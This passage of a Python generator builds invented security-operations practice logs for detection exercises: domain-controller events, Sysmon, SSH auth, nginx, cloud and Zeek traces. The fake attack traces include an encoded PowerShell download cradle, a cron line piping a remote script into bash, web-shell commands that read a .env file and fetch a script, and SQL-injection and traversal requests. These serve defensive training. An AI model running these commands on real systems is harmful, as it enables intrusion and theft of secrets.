"""Security Operations S1/S2 practice data: deterministic generators (invented data, documentation IP ranges)."""
import csv
import gzip
import io
import json
import random
from datetime import datetime, timedelta, timezone

UTC = timezone.utc
USERS = ["t.adeyemi", "a.owusu", "f.mensah", "s.okafor", "k.boateng", "c.eze", "j.mwangi", "w.kamau", "h.conteh",
         "m.kamara", "i.sesay", "a.bangura", "n.otieno", "b.adebayo", "e.nkrumah", "o.balogun", "p.wanjiku", "r.koroma"]
CLIENTS = [f"10.30.{i // 50}.{10 + i % 50}" for i in range(120)]  # Lagos internal


def _iso(t):
    return t.strftime("%Y-%m-%dT%H:%M:%S.") + f"{t.microsecond // 1000:03d}Z"


def jl(rows):
    return "".join(json.dumps(r, separators=(",", ":")) + "\n" for r in rows)


# ---------------- S1 M1: Lagos domain controller ----------------
def lagos_dc():
    rng = random.Random(20270511)
    base = datetime(2027, 5, 11, 0, 0, tzinfo=UTC)
    ev = []
    weights = {4624: .35, 4634: .25, 4768: .10, 4769: .15, 4776: .05, 4672: .04, 4688: .06}
    ids, w = list(weights), list(weights.values())
    for _ in range(25000 - 1340 - 214 - 6):
        t = base + timedelta(seconds=rng.uniform(0, 6 * 3600))
        eid = rng.choices(ids, w)[0]
        e = {"TimeCreated": _iso(t), "Computer": rng.choice(["LOS-DC01.kfl.local"] * 6 + ["LOS-FS01.kfl.local", "LOS-APP01.kfl.local"]),
             "EventID": eid, "TargetUserName": rng.choice(USERS)}
        if eid in (4624, 4634):
            e.update(LogonType=rng.choice([3, 3, 3, 2, 10]), IpAddress=rng.choice(CLIENTS))
        if eid == 4688:
            e.update(NewProcessName=rng.choice([r"C:\Windows\System32\svchost.exe", r"C:\Windows\System32\conhost.exe"]), CommandLine="")
        if eid in (4768, 4769, 4776):
            e["IpAddress"] = rng.choice(CLIENTS)
        ev.append((t, e))
    ip = "198.51.100.23"
    for i in range(1340):  # username guessing 01:12-01:19
        t = base + timedelta(hours=1, minutes=12, seconds=i * 420 / 1340)
        ev.append((t, {"TimeCreated": _iso(t), "Computer": "LOS-DC01.kfl.local", "EventID": 4625, "LogonType": 3,
                       "TargetUserName": f"user{rng.randint(1, 1200):04d}" if i % 10 else rng.choice(["admin", "administrator", "test"]),
                       "IpAddress": ip, "Status": "0xC000006D", "SubStatus": "0xC0000064"}))
    real = [u for u in USERS] + [f"staff{n:03d}" for n in range(1, 197)]
    for i, u in enumerate(real[:214]):  # spray 01:21-01:24
        t = base + timedelta(hours=1, minutes=21, seconds=i * 230 / 214)
        if u == "t.adeyemi":
            continue
        ev.append((t, {"TimeCreated": _iso(t), "Computer": "LOS-DC01.kfl.local", "EventID": 4625, "LogonType": 3,
                       "TargetUserName": u, "IpAddress": ip, "Status": "0xC000006D", "SubStatus": "0xC000006A"}))
    t0 = datetime(2027, 5, 11, 1, 24, 51, tzinfo=UTC)
    follow = [(t0, "LOS-DC01.kfl.local", {"EventID": 4624, "LogonType": 3, "TargetUserName": "t.adeyemi", "IpAddress": ip}),
              (t0.replace(minute=27, second=2), "LOS-FS01.kfl.local", {"EventID": 4648, "SubjectUserName": "t.adeyemi", "TargetUserName": "administrator", "TargetServerName": "LOS-FS01"}),
              (t0.replace(minute=27, second=40), "LOS-FS01.kfl.local", {"EventID": 4720, "SubjectUserName": "t.adeyemi", "TargetUserName": "svc-backup2"}),
              (t0.replace(minute=28, second=5), "LOS-FS01.kfl.local", {"EventID": 4732, "SubjectUserName": "t.adeyemi", "MemberName": "svc-backup2", "TargetUserName": "Administrators"}),
              (t0.replace(minute=31, second=12), "LOS-FS01.kfl.local", {"EventID": 4688, "SubjectUserName": "svc-backup2", "NewProcessName": r"C:\Windows\System32\net.exe", "CommandLine": "net user svc-backup2 /domain"}),
              (t0.replace(minute=33, second=18), "LOS-FS01.kfl.local", {"EventID": 1102, "SubjectUserName": "svc-backup2"})]
    for t, host, extra in follow:
        ev.append((t, {"TimeCreated": _iso(t), "Computer": host, **extra}))
    ev.sort(key=lambda x: x[0])
    return jl(e for _, e in ev)


# ---------------- S1 M2: Accra laptop Sysmon ----------------
def accra_sysmon():
    rng = random.Random(20270512)
    base = datetime(2027, 5, 12, 8, 0, tzinfo=UTC)
    host = "ACC-FIN-07.kfl.local"
    ev, g = [], 0

    def guid():
        nonlocal g
        g += 1
        return "{%08x-1a2b-6f3c-0000-0010%08x}" % (0xACC00000 + g, g)

    bg = [r"C:\Program Files\Google\Chrome\Application\chrome.exe", r"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE",
          r"C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE", r"C:\Users\ama\AppData\Local\Microsoft\Teams\current\Teams.exe",
          r"C:\Windows\System32\svchost.exe", r"C:\Program Files\Microsoft OneDrive\OneDrive.exe"]
    explorer = guid()
    for _ in range(7700):
        t = base + timedelta(seconds=rng.uniform(0, 9 * 3600))
        img = rng.choice(bg)
        eid = rng.choice([1, 3, 3, 3, 11, 22, 22])
        e = {"UtcTime": _iso(t), "Computer": host, "EventID": eid, "Image": img, "ProcessGuid": guid(), "User": "KFL\\ama"}
        if eid == 1:
            e.update(ParentImage=r"C:\Windows\explorer.exe", ParentProcessGuid=explorer, CommandLine=f'"{img}"')
        elif eid == 3:
            e.update(DestinationIp=f"192.0.2.{rng.randint(1, 250)}", DestinationPort=443, DestinationHostname=rng.choice(["outlook.office365.com", "www.google.com", "teams.microsoft.com"]))
        elif eid == 11:
            e.update(TargetFilename=rf"C:\Users\ama\Documents\report_{rng.randint(1, 99)}.xlsx")
        else:
            e.update(QueryName=rng.choice(["outlook.office365.com", "www.google.com", "teams.microsoft.com", "onedrive.live.com"]))
        ev.append((t, e))
    t = base + timedelta(hours=1)  # decoy: signed IT admin script
    ev.append((t, {"UtcTime": _iso(t), "Computer": host, "EventID": 1, "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                   "CommandLine": r'powershell.exe -File "C:\Program Files\KFL\scripts\inventory.ps1"', "ParentImage": r"C:\Windows\System32\svchost.exe",
                   "ProcessGuid": guid(), "ParentProcessGuid": guid(), "User": "NT AUTHORITY\\SYSTEM"}))
    import base64
    cradle = "IEX (New-Object Net.WebClient).DownloadString('http://cdn-invoices.example/a.ps1')"
    enc = base64.b64encode(cradle.encode("utf-16-le")).decode()
    t = datetime(2027, 5, 12, 10, 41, 7, tzinfo=UTC)
    gx, gc, gp, gs = guid(), guid(), guid(), guid()
    chain = [
        (0, {"EventID": 1, "Image": bg[2], "CommandLine": rf'"{bg[2]}" /e "C:\Users\ama\Downloads\Invoice_May_2027.xlsm"', "ParentImage": r"C:\Windows\explorer.exe", "ProcessGuid": gx, "ParentProcessGuid": explorer}),
        (4, {"EventID": 1, "Image": r"C:\Windows\System32\cmd.exe", "CommandLine": f"cmd.exe /c powershell -nop -w hidden -enc {enc}", "ParentImage": bg[2], "ProcessGuid": gc, "ParentProcessGuid": gx}),
        (5, {"EventID": 1, "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "CommandLine": f"powershell -nop -w hidden -enc {enc}", "ParentImage": r"C:\Windows\System32\cmd.exe", "ProcessGuid": gp, "ParentProcessGuid": gc}),
        (6, {"EventID": 22, "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "QueryName": "cdn-invoices.example", "ProcessGuid": gp}),
        (7, {"EventID": 3, "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "DestinationIp": "203.0.113.88", "DestinationPort": 80, "DestinationHostname": "cdn-invoices.example", "ProcessGuid": gp}),
        (12, {"EventID": 11, "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "TargetFilename": r"C:\Users\ama\AppData\Roaming\syncsvc.exe", "ProcessGuid": gp}),
        (14, {"EventID": 13, "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "TargetObject": r"HKU\S-1-5-21-1111-2222-3333-1104\Software\Microsoft\Windows\CurrentVersion\Run\SyncService", "Details": r"C:\Users\ama\AppData\Roaming\syncsvc.exe", "ProcessGuid": gp}),
        (16, {"EventID": 1, "Image": r"C:\Users\ama\AppData\Roaming\syncsvc.exe", "CommandLine": r"C:\Users\ama\AppData\Roaming\syncsvc.exe", "ParentImage": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "ProcessGuid": gs, "ParentProcessGuid": gp,
              "Hashes": "SHA256=3F9A2C1B7E0D4A5B6C7D8E9F0A1B2C3D4E5F60718293A4B5C6D7E8F901234567"}),
    ]
    for dt, extra in chain:
        tt = t + timedelta(seconds=dt)
        ev.append((tt, {"UtcTime": _iso(tt), "Computer": host, "User": "KFL\\ama", **extra}))
    for k in range(250):
        tt = t + timedelta(seconds=20 + k * 60 + rng.uniform(-6, 6))
        ev.append((tt, {"UtcTime": _iso(tt), "Computer": host, "User": "KFL\\ama", "EventID": 3, "Image": r"C:\Users\ama\AppData\Roaming\syncsvc.exe",
                        "DestinationIp": "203.0.113.88", "DestinationPort": 443, "ProcessGuid": gs}))
    ev.sort(key=lambda x: x[0])
    return jl(e for _, e in ev)


# ---------------- S1 M3: Nairobi portal auth logs ----------------
def nbo_auth():
    """Return {filename: bytes} for auth.log and rotations (oldest compressed)."""
    rng = random.Random(20270509)
    lines = []
    start = datetime(2027, 5, 1, 9, 20, tzinfo=UTC)
    pid = 2000
    names = ["root", "admin", "ubuntu", "test", "oracle", "deploy", "git", "postgres"]
    for ip, n in (("203.0.113.5", 18000), ("198.51.100.61", 9000), ("203.0.113.77", 4100)):
        for _ in range(n):
            t = start + timedelta(seconds=rng.uniform(0, (5 * 86400 if ip == "203.0.113.77" else 8 * 86400)))
            u = rng.choice(names)
            pid += 1
            inv = "invalid user " if u not in ("root", "deploy", "ubuntu") else ""
            lines.append((t, f"sshd[{pid}]: Failed password for {inv}{u} from {ip} port {rng.randint(30000, 65000)} ssh2"))
    for d in range(9):  # legitimate admin key logins
        t = datetime(2027, 5, 1 + d, 7, 5, tzinfo=UTC)
        lines.append((t, f"sshd[{pid + d}]: Accepted publickey for wanjiru from 192.0.2.10 port 50111 ssh2: ED25519 SHA256:exampleKeyHash"))
    c = datetime(2027, 5, 6, 3, 14, 22, tzinfo=UTC)
    seq = [(0, "sshd[9001]: Accepted password for deploy from 203.0.113.77 port 40212 ssh2"),
           (1, "sshd[9001]: pam_unix(sshd:session): session opened for user deploy(uid=1001) by (uid=0)"),
           (39, "sudo:   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/bash"),
           (78, "useradd[9050]: new user: name=sysupd, UID=0, GID=0, home=/root, shell=/bin/bash, from=/dev/pts/0"),
           (110, "crontab[9061]: (root) REPLACE (root)"),
           (188, "sudo:   deploy : TTY=pts/0 ; PWD=/root ; USER=root ; COMMAND=/usr/bin/tee -a /root/.ssh/authorized_keys"),
           (223, "systemd[1]: Created unit dbus-update.service")]
    for dt, l in seq:
        lines.append((c + timedelta(seconds=dt), l))
    for k in range(18):  # root cron every 10 min after compromise
        t = datetime(2027, 5, 6, 3, 20, tzinfo=UTC) + timedelta(minutes=10 * k)
        lines.append((t, f"CRON[{9100 + k}]: (root) CMD (curl -s http://203.0.113.77/u.sh | bash)"))
    lines.sort(key=lambda x: x[0])
    fmt = lambda t, l: f"{t:%Y-%m-%dT%H:%M:%S}+00:00 nbo-portal01 {l}\n"
    days = {}
    for t, l in lines:
        days.setdefault(t.date(), []).append(fmt(t, l))
    order = sorted(days)  # rotate: newest 2 days auth.log, then .1, then gz files
    chunks = [order[-2:], order[-4:-2], order[-6:-4], order[-8:-6], order[:-8]]
    out = {}
    for i, ch in enumerate(chunks):
        text = "".join(x for d in ch for x in days[d]).encode()
        if i == 0:
            out["auth.log"] = text
        elif i == 1:
            out["auth.log.1"] = text
        else:
            out[f"auth.log.{i}.gz"] = gzip.compress(text, mtime=0)
    return out


# ---------------- S1 M4: portal nginx week ----------------
def portal_week():
    rng = random.Random(20270503)
    lb = "10.40.0.5"
    out = []
    base = datetime(2027, 5, 3, tzinfo=UTC)
    span = 7 * 86400
    clients = [f"192.0.2.{i}" for i in range(2, 250)]
    normal = ["/", "/track?id=KFL-%d", "/login", "/account", "/invoices", "/static/app.css", "/documents"]
    plan = [("scan", 38900), ("sqli", 1020), ("trav", 210), ("cmdi", 95), ("cred", 3400)]
    total_attack = sum(n for _, n in plan)
    for _ in range(150000 - total_attack - 6):
        t = base + timedelta(seconds=rng.uniform(0, span))
        p = rng.choice(normal)
        p = p % rng.randint(1000, 1999) if "%d" in p else p
        m, s = ("POST", rng.choice([302, 302, 401])) if p == "/login" else ("GET", 200)
        out.append((t, rng.choice(clients), m, p, s, rng.randint(300, 9000)))
    sc_ips = ["198.51.100.%d" % i for i in range(10, 40)]
    paths = ["/wp-admin/", "/.git/config", "/.env", "/phpmyadmin/", "/admin.php", "/backup.zip", "/server-status", "/xmlrpc.php"]
    for kind, n in plan:
        for i in range(n):
            t = base + timedelta(seconds=rng.uniform(0, span))
            ip = rng.choice(sc_ips)
            if kind == "scan":
                out.append((t, ip, "GET", rng.choice(paths) + ("" if i % 3 else f"?v={i}"), rng.choice([404, 403]), 150))
            elif kind == "sqli":
                out.append((t, ip, "GET", "/track?id=KFL-1042%27%20UNION%20SELECT%20username,password%20FROM%20users--", 400, 120))
            elif kind == "trav":
                out.append((t, ip, "GET", "/documents/view?file=..%2f..%2f..%2fetc%2fpasswd", 400, 120))
            elif kind == "cmdi":
                out.append((t, ip, "GET", "/track?id=KFL-1%3Bid", 400, 120))
            else:
                out.append((t, ip, "POST", "/login", 401, 210))
    ws = "198.51.100.140"
    t = datetime(2027, 5, 7, 22, 41, 9, tzinfo=UTC)
    out.append((t, ws, "POST", "/documents/upload", 200, 512))
    for k, cmd in enumerate(["id", "uname%20-a", "ls%20/var/www", "cat%20/var/www/.env", "curl%20-s%20http://198.51.100.140/k.sh%20-o%20/tmp/k.sh"]):
        out.append((t + timedelta(minutes=2 + k * 3), ws, "GET", f"/uploads/invoice-scan.php?c={cmd}", 200, [54, 110, 380, 1240, 0][k]))
    out.sort(key=lambda x: x[0])
    lines = [f'{lb} - - [{t:%d/%b/%Y:%H:%M:%S +0000}] "{m} {p} HTTP/1.1" {s} {b} "-" "Mozilla/5.0" xff="{ip}"' for t, ip, m, p, s, b in out]
    for k in range(6):
        lines.insert(20000 * (k + 1), "### truncated line during rotation ###")
    err = (f"2027/05/07 22:41:09 [warn] 1201#1201: *88231 upload accepted: invoice-scan.php.jpg stored as invoice-scan.php (type check by extension), client: {lb}, xff: {ws}\n"
           f"2027/05/07 22:47:15 [error] 1201#1201: *88302 PHP warning: shell_exec() used in /var/www/uploads/invoice-scan.php, client: {lb}, xff: {ws}\n")
    return "\n".join(lines) + "\n", err


# ---------------- S1 M5: cloud ----------------
def cloud():
    rng = random.Random(20270514)
    base = datetime(2027, 5, 12, tzinfo=UTC)
    ct = []
    roles = ["kfl-ci-deploy", "kfl-warehouse-etl", "kfl-photos-sync"]
    for _ in range(40000 - 5):
        t = base + timedelta(seconds=rng.uniform(0, 3 * 86400))
        ev = rng.choice(["GetObject", "PutObject", "ListObjectsV2", "DescribeInstances", "AssumeRole", "GetQueryResults"])
        src = {"GetObject": "s3", "PutObject": "s3", "ListObjectsV2": "s3", "DescribeInstances": "ec2", "AssumeRole": "sts", "GetQueryResults": "athena"}[ev]
        ct.append((t, {"eventTime": t.strftime("%Y-%m-%dT%H:%M:%SZ"), "eventSource": f"{src}.amazonaws.com", "eventName": ev,
                       "userIdentity": {"type": "AssumedRole", "userName": rng.choice(roles)}, "sourceIPAddress": f"192.0.2.{rng.randint(1, 30)}",
                       "userAgent": "aws-sdk-python/1.35", "awsRegion": "eu-west-1", "recipientAccountId": "111122223333"}))
    ip = "203.0.113.201"
    seq = [("00:58:03", "sts", "GetCallerIdentity", None, {}), ("00:58:40", "s3", "ListBuckets", None, {}),
           ("01:00:12", "s3", "PutBucketPolicy", None, {"bucketName": "kfl-delivery-photos", "policy": "Principal:*,Action:s3:GetObject"}),
           ("01:02:11", "iam", "CreateAccessKey", None, {"userName": "build-legacy"}),
           ("01:04:55", "cloudtrail", "StopLogging", "AccessDenied", {"name": "kfl-org-trail"})]
    for hhmmss, src, ev, err, params in seq:
        h, m, s = map(int, hhmmss.split(":"))
        t = datetime(2027, 5, 14, h, m, s, tzinfo=UTC)
        e = {"eventTime": t.strftime("%Y-%m-%dT%H:%M:%SZ"), "eventSource": f"{src}.amazonaws.com", "eventName": ev,
             "userIdentity": {"type": "IAMUser", "userName": "build-legacy", "accessKeyId": "AKIAEXAMPLELEGACY01"},
             "sourceIPAddress": ip, "userAgent": "aws-cli/2.15.0", "awsRegion": "eu-west-1", "requestParameters": params, "recipientAccountId": "111122223333"}
        if err:
            e["errorCode"] = err
        ct.append((t, e))
    ct.sort(key=lambda x: x[0])
    si, au = [], []
    cities = [("Accra", "GH"), ("Lagos", "NG"), ("Nairobi", "KE"), ("Freetown", "SL")]
    for _ in range(11990):
        t = base + timedelta(seconds=rng.uniform(0, 3 * 86400))
        city, cc = rng.choice(cities)
        si.append((t, {"createdDateTime": t.strftime("%Y-%m-%dT%H:%M:%SZ"), "userPrincipalName": f"{rng.choice(USERS)}@kfl.example",
                       "appDisplayName": rng.choice(["Office 365 Exchange Online", "Microsoft Teams", "SharePoint Online"]),
                       "ipAddress": f"192.0.2.{rng.randint(30, 200)}", "location": {"city": city, "countryOrRegion": cc},
                       "status": {"errorCode": 0}, "authenticationRequirement": "multiFactorAuthentication"}))
    for t, city, cc, ipx in ((datetime(2027, 5, 13, 8, 2, tzinfo=UTC), "Accra", "GH", "192.0.2.77"),
                             (datetime(2027, 5, 13, 8, 21, tzinfo=UTC), "Amsterdam", "NL", "198.51.100.210")):
        si.append((t, {"createdDateTime": t.strftime("%Y-%m-%dT%H:%M:%SZ"), "userPrincipalName": "f.mensah@kfl.example",
                       "appDisplayName": "Office 365 Exchange Online", "ipAddress": ipx, "location": {"city": city, "countryOrRegion": cc},
                       "status": {"errorCode": 0}, "authenticationRequirement": "singleFactorAuthentication" if cc == "NL" else "multiFactorAuthentication",
                       "clientAppUsed": "IMAP4" if cc == "NL" else "Browser"}))
    si.sort(key=lambda x: x[0])
    t = datetime(2027, 5, 13, 8, 25, tzinfo=UTC)
    au.append({"CreationTime": t.strftime("%Y-%m-%dT%H:%M:%S"), "Operation": "New-InboxRule", "UserId": "f.mensah@kfl.example", "ClientIP": "198.51.100.210",
               "Parameters": [{"Name": "Name", "Value": ".."}, {"Name": "SubjectContainsWords", "Value": "invoice"},
                              {"Name": "ForwardTo", "Value": "acc-archive@mailbox.example"}, {"Name": "MarkAsRead", "Value": "True"}]})
    for _ in range(200):
        tt = base + timedelta(seconds=rng.uniform(0, 3 * 86400))
        au.append({"CreationTime": tt.strftime("%Y-%m-%dT%H:%M:%S"), "Operation": rng.choice(["FileAccessed", "MailItemsAccessed", "FileModified"]),
                   "UserId": f"{rng.choice(USERS)}@kfl.example", "ClientIP": f"192.0.2.{rng.randint(30, 200)}"})
    au.sort(key=lambda x: x["CreationTime"])
    return jl(e for _, e in ct), jl(e for _, e in si), jl(au)


def vpn_csv():
    rng = random.Random(20270515)
    out = io.StringIO()
    w = csv.writer(out)
    w.writerow(["ts", "user", "src_ip", "outcome", "office"])
    base = datetime(2027, 5, 1, tzinfo=UTC)
    rows = []
    for _ in range(3000):
        t = base + timedelta(seconds=rng.uniform(0, 14 * 86400))
        rows.append((t, rng.choice(USERS), f"192.0.2.{rng.randint(1, 250)}", rng.choice(["success"] * 9 + ["failure"]), rng.choice(["Lagos", "Accra", "Nairobi", "Freetown"])))
    rows.append((datetime(2027, 5, 9, 23, 40, 12, tzinfo=UTC), "s.okafor", "198.51.100.23", "success", "Lagos"))
    for t, *r in sorted(rows):
        w.writerow([t.strftime("%Y-%m-%d %H:%M:%S"), *r])
    return out.getvalue()


INDICATORS = "ip,source\n198.51.100.23,lagos spray\n203.0.113.77,nairobi ssh\n198.51.100.140,portal web shell\n203.0.113.201,aws key abuse\n203.0.113.88,accra c2\n"


# ---------------- S2: Nairobi Zeek week ----------------
ALLOW = ["microsoft.com", "windowsupdate.com", "office.com", "office365.com", "google.com", "gstatic.com", "cloudflare.com", "amazonaws.com", "kfl.example"]


def zeek_week(conn_lines=200000):
    """Return {filename: text} for conn, dns, http, ssl, x509 logs (Zeek JSON) plus allowlist, domain ages and changes."""
    rng = random.Random(20270601)
    base = datetime(2027, 6, 1, tzinfo=UTC)
    hosts = [f"10.40.{rng.randint(10, 40)}.{rng.randint(10, 250)}" for _ in range(60)]
    hosts[0], hosts[1], hosts[2], hosts[3] = "10.40.12.33", "10.40.30.5", "10.40.15.20", "10.40.2.10"
    dests = {"outlook.office365.com": "192.0.2.10", "www.google.com": "192.0.2.11", "teams.microsoft.com": "192.0.2.12",
             "update.windowsupdate.com": "192.0.2.13", "portal.kfl.example": "192.0.2.14", "s3.eu-west-1.amazonaws.com": "192.0.2.15",
             "cdn.cloudflare.com": "192.0.2.16", "fonts.gstatic.com": "192.0.2.17"}
    conn, dns, http, ssl, x509 = [], [], [], [], []
    uid_n = [0]

    def uid():
        uid_n[0] += 1
        return "C%016x" % (uid_n[0] * 2654435761 % (1 << 64))

    def c(t, src, dst, port, service, dur, ob, rb, state="SF", proto="tcp"):
        u = uid()
        conn.append((t, {"ts": round(t.timestamp(), 6), "uid": u, "id.orig_h": src, "id.orig_p": rng.randint(49152, 65535), "id.resp_h": dst,
                         "id.resp_p": port, "proto": proto, "service": service, "duration": round(dur, 3), "orig_bytes": ob, "resp_bytes": rb, "conn_state": state}))
        return u

    names = list(dests)
    budget = conn_lines - 8640 - 3800 - 12000 - 400
    for _ in range(budget):
        t = base + timedelta(seconds=rng.uniform(0, 7 * 86400))
        src = rng.choice(hosts)
        name = rng.choice(names)
        u = c(t, src, dests[name], 443, "ssl", rng.uniform(0.2, 120), rng.randint(400, 40000), rng.randint(2000, 900000))
        if rng.random() < 0.15:
            dns.append((t, {"ts": round(t.timestamp(), 6), "uid": uid(), "id.orig_h": src, "id.resp_h": "10.40.0.1", "query": name, "qtype_name": "A", "rcode_name": "NOERROR", "answers": [dests[name]]}))
        if rng.random() < 0.05:
            ssl.append((t, {"ts": round(t.timestamp(), 6), "uid": u, "id.orig_h": src, "id.resp_h": dests[name], "server_name": name, "version": "TLSv13", "ja3": "771,4865-4866,0-23-65281,29-23,0"}))
    # beacon from NBO-HR-03 days 2-7
    c2 = "198.51.100.199"
    t = base + timedelta(days=1, hours=1)
    first = True
    while t < base + timedelta(days=7) and len(conn) < budget + 8640:
        u = c(t, "10.40.12.33", c2, 443, "ssl", rng.uniform(0.3, 0.8), rng.randint(310, 340), rng.randint(180, 210))
        if first or rng.random() < 0.02:
            ssl.append((t, {"ts": round(t.timestamp(), 6), "uid": u, "id.orig_h": "10.40.12.33", "id.resp_h": c2, "server_name": "updates.cloudsync-cdn.example",
                            "version": "TLSv12", "ja3": "a0e9f5d64349fb13191bc781f81f42e1", "cert_chain_fps": ["fp-beacon-01"]}))
            if first:
                x509.append((t, {"ts": round(t.timestamp(), 6), "fingerprint": "fp-beacon-01", "certificate.subject": "CN=updates.cloudsync-cdn.example",
                                 "certificate.issuer": "CN=R11,O=Let's Encrypt,C=US", "certificate.not_valid_before": "2027-05-22T00:00:00Z",
                                 "certificate.not_valid_after": "2027-08-20T00:00:00Z"}))
                dns.append((t, {"ts": round(t.timestamp(), 6), "uid": uid(), "id.orig_h": "10.40.12.33", "id.resp_h": "10.40.0.1",
                                "query": "updates.cloudsync-cdn.example", "qtype_name": "A", "rcode_name": "NOERROR", "answers": [c2]}))
            first = False
        t += timedelta(seconds=60 * rng.uniform(0.92, 1.08))
    # exfil day 6
    te = base + timedelta(days=5, hours=2, minutes=13)
    c(te, "10.40.12.33", c2, 443, "ssl", 1820.4, 1_900_000_000, 48_000)
    # scanner day 4 14:00
    for k in range(3800):
        ts = base + timedelta(days=3, hours=14, seconds=k * 0.9)
        c(ts, "10.40.30.5", f"10.40.{rng.randint(1, 60)}.{rng.randint(1, 254)}", rng.choice([22, 80, 135, 139, 443, 445, 3389, 8080]), "-", 0.0, 0, 0,
          state=rng.choice(["S0", "REJ"]))
    # DNS tunnel day 5
    import string
    alpha = string.ascii_lowercase + "234567"
    for k in range(12000):
        ts = base + timedelta(days=4, hours=21, seconds=k * 1.2)
        label = "".join(rng.choice(alpha) for _ in range(rng.randint(44, 60)))
        dns.append((ts, {"ts": round(ts.timestamp(), 6), "uid": uid(), "id.orig_h": "10.40.15.20", "id.resp_h": "10.40.0.1",
                         "query": f"{label}.t1.datalink-sync.example", "qtype_name": rng.choice(["TXT"] * 7 + ["A"] * 3),
                         "rcode_name": rng.choice(["NOERROR"] * 9 + ["NXDOMAIN"]), "answers": []}))
        c(ts, "10.40.15.20", "10.40.0.1", 53, "dns", 0.02, 90, 140, proto="udp")
    # odd internal TLS service
    for k in range(400):
        ts = base + timedelta(seconds=k * 1500)
        u = c(ts, rng.choice(hosts[4:]), "10.40.2.10", 8443, "ssl", 1.2, 600, 3000)
        if k == 0:
            ssl.append((ts, {"ts": round(ts.timestamp(), 6), "uid": u, "id.orig_h": hosts[5], "id.resp_h": "10.40.2.10", "server_name": "nbo-srv-app",
                             "version": "TLSv10", "cert_chain_fps": ["fp-selfsigned-01"]}))
            x509.append((ts, {"ts": round(ts.timestamp(), 6), "fingerprint": "fp-selfsigned-01", "certificate.subject": "CN=nbo-srv-app",
                              "certificate.issuer": "CN=nbo-srv-app", "certificate.not_valid_before": "2021-03-01T00:00:00Z", "certificate.not_valid_after": "2031-03-01T00:00:00Z"}))
    # http: one clear-text download
    th = base + timedelta(days=1, hours=0, minutes=59)
    u = c(th, "10.40.12.33", "203.0.113.91", 80, "http", 0.4, 210, 2300)
    http.append((th, {"ts": round(th.timestamp(), 6), "uid": u, "id.orig_h": "10.40.12.33", "id.resp_h": "203.0.113.91", "method": "GET",
                      "host": "203.0.113.91", "uri": "/stage2/cfg.bin", "status_code": 200, "user_agent": "Microsoft BITS/7.8", "response_body_len": 2048}))
    files = {}
    for name, rows in (("conn.log", conn), ("dns.log", dns), ("http.log", http), ("ssl.log", ssl), ("x509.log", x509)):
        rows.sort(key=lambda x: x[0])
        files[name] = jl(r for _, r in rows)
    files["allowlist.csv"] = "domain\n" + "\n".join(ALLOW) + "\n"
    files["domain-ages.csv"] = ("domain,registered\ncloudsync-cdn.example,2027-05-21\ndatalink-sync.example,2027-05-27\n"
                                + "".join(f"{d},2005-01-01\n" for d in ALLOW))
    files["changes.csv"] = ("id,date,host,summary,approved_by\nCHG-1042,2027-06-04,NBO-IT-LAB01 10.40.30.5,Quarterly internal vulnerability scan 14:00-15:00,Wanjiru Kamau\n"
                            "CHG-1050,2027-06-05,NBO-SRV-APP 10.40.2.10,Monitoring agent certificate renewal postponed,Wanjiru Kamau\n")
    files["hosts.csv"] = "ip,hostname\n10.40.12.33,NBO-HR-03\n10.40.30.5,NBO-IT-LAB01\n10.40.15.20,NBO-ACC-02\n10.40.2.10,NBO-SRV-APP\n"
    return files


# ---------------- S3: labelled attack sets and two weeks of benign events ----------------
PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
CMD = r"C:\Windows\System32\cmd.exe"
EXCEL = r"C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE"
WORD = r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"


def _proc(t, host, user, image, cmd, parent, extra=None):
    e = {"_category": "process_creation", "UtcTime": t.strftime("%Y-%m-%d %H:%M:%S"), "Computer": host, "User": user,
         "Image": image, "OriginalFileName": image.rsplit("\\", 1)[-1].upper().replace("POWERSHELL.EXE", "PowerShell.EXE"),
         "CommandLine": cmd, "ParentImage": parent}
    e.update(extra or {})
    return e


def s3_attack_sets():
    """Return {set_name: [events]} of labelled attack events (each set holds 3+ true positives)."""
    import base64
    enc = base64.b64encode("IEX (New-Object Net.WebClient).DownloadString('http://cdn-invoices.example/a.ps1')".encode("utf-16-le")).decode()
    t = datetime(2027, 7, 1, 10, tzinfo=UTC)
    h = ["ACC-FIN-07", "LOS-FIN-11", "NBO-HR-03"]
    sets = {
        "office-macro-chain": [_proc(t + timedelta(minutes=i), h[i], "KFL\\user", CMD if i % 2 == 0 else PS,
                                     f"cmd.exe /c powershell -nop -w hidden -enc {enc}" if i % 2 == 0 else f"powershell -nop -w hidden -enc {enc}",
                                     [EXCEL, WORD, EXCEL][i]) for i in range(3)],
        "encoded-powershell": [_proc(t + timedelta(hours=i), h[i], "KFL\\user", PS, f"powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand {enc}", CMD) for i in range(3)],
        "run-key-persistence": [{"_category": "registry_set", "EventType": "SetValue", "Computer": h[i], "Image": PS,
                                 "TargetObject": rf"HKU\S-1-5-21-1-2-3-110{i}\Software\Microsoft\Windows\CurrentVersion\Run\{n}",
                                 "Details": rf"C:\Users\u{i}\AppData\Roaming\{n.lower()}.exe"} for i, n in enumerate(["SyncService", "OneDriveUpd", "AdobeHelper"])],
        "password-spray": [{"_category": "security", "EventID": 4625, "LogonType": 3, "TargetUserName": u, "IpAddress": "198.51.100.23",
                            "SubStatus": "0xC000006A", "Computer": "LOS-DC01"} for u in ("a.owusu", "f.mensah", "s.okafor", "k.boateng")],
        "new-local-admin": [{"_category": "security", "EventID": 4732, "TargetUserName": "Administrators", "MemberName": m,
                             "SubjectUserName": s, "Computer": c} for m, s, c in (("svc-backup2", "t.adeyemi", "LOS-FS01"), ("helpdesk9", "c.eze", "ACC-FS01"), ("tmpadmin", "n.otieno", "NBO-APP02"))],
